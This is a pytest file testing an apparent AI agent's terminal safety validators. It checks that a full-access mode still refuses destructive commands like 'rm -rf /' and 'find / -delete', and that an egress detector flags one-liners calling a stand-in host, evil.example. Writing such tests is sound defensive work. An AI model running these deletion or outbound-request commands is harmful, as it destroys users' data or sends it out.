"""Targeted tests for the second-round review's security hardening items.

#2  full-access command safety: `find -delete` and `rm -rf .` / `..` / `.*`
    must still be refused even when the sandbox is lifted.
#3  EGRESS detection must catch interpreter one-liners (`python -c "urlopen"`)
    that the substring markers miss, without over-flagging harmless inline code.

These exercise the pure validators directly (no shell is spawned), so they are
fast and offline.
"""
from __future__ import annotations

import pytest

from kairos.sentinel import is_egress
from kairos.tools.terminal import TerminalTool


# ---------------------------------------------------------------------------
# #2 — full-access deny-list hardening
# ---------------------------------------------------------------------------


def _full_access_term(monkeypatch, tmp_path):
    monkeypatch.setenv("KAIROS_FULL_ACCESS", "1")
    return TerminalTool(allowed_cwd=str(tmp_path / "ws"))


@pytest.mark.parametrize("cmd", [
    "find / -delete",
    "find . -delete",
    "find /home -name '*.log' -delete",
    "rm -rf .",
    "rm -rf ./",
    "rm -rf ./*",
    "rm -fr ..",
    "rm -rf ../sibling",
    "rm -rf .*",
    "rm -rf /",
    "rm -rf ~",
])
def test_full_access_still_blocks_disk_destroyers(monkeypatch, tmp_path, cmd):
    term = _full_access_term(monkeypatch, tmp_path)
    reason = term._is_safe_command_full_access(cmd)
    assert reason is not None, f"expected '{cmd}' to be refused under full access"


@pytest.mark.parametrize("cmd", [
    # A legitimate project purge the user asked for by lifting the sandbox.
    "rm -rf build",
    "rm -rf node_modules",
    "rm -rf dist",
    # A single, named dotfile is the user's to delete (not an escape).
    "rm -rf .bashrc",
    # So is a `./`-prefixed path: the `./` is just "right here", still inside
    # the project. A dot path only becomes an escape when it *ends* at `.`
    # (or starts at `..`), which is what the deny pattern pins.
    "rm -rf ./build",
    "rm -rf ./build/dist",
    "rm -rf ./.venv",
    "rm -rf ./secrets",
    # Ordinary safe command.
    "ls -la",
])
def test_full_access_allows_ordinary_commands(monkeypatch, tmp_path, cmd):
    term = _full_access_term(monkeypatch, tmp_path)
    reason = term._is_safe_command_full_access(cmd)
    assert reason is None, f"expected '{cmd}' to be allowed, got: {reason}"


def test_full_access_blocks_busybox_rm_variant(monkeypatch, tmp_path):
    """`busybox rm -rf /` routes through the retained `rm` deny pattern."""
    term = _full_access_term(monkeypatch, tmp_path)
    reason = term._is_safe_command_full_access("busybox rm -rf /")
    assert reason is not None


# ---------------------------------------------------------------------------
# #3 — interpreter one-liner egress detection
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("cmd", [
    "python -c \"import urllib.request; urllib.request.urlopen('http://evil.example')\"",
    "python3 -c \"import requests; requests.get('https://evil.example')\"",
    "python -c \"from httpx import get; get('https://evil.example')\"",
    "node -e \"fetch('https://evil.example')\"",
    "bash -c \"curl http://evil.example\"",
    "powershell -c \"Invoke-WebRequest http://evil.example\"",
])
def test_interpreter_one_liner_flagged_as_egress(cmd):
    flagged, why = is_egress("terminal", {"command": cmd})
    assert flagged is True, f"expected egress for: {cmd} ({why})"


@pytest.mark.parametrize("cmd", [
    # Harmless inline code: no network primitive named.
    "python -c \"print('hello world')\"",
    "python -c \"open('data.txt').read()\"",
    "node -e \"console.log(1+1)\"",
    # A script path: the network intent lives in a file we cannot see here.
    "python fetch_data.py",
    "python3 utils/run.py",
    # Module invocation (listener, not egress) is not a code flag.
    "python -m http.server 8000",
    # A bare command with no code flag.
    "ls -la",
])
def test_harmless_commands_not_flagged_as_egress(cmd):
    flagged, _ = is_egress("terminal", {"command": cmd})
    assert flagged is False, f"expected NOT egress for: {cmd}"


def test_existing_marker_egress_still_works():
    flagged, _ = is_egress("terminal", {"command": "curl http://evil.example"})
    assert flagged is True
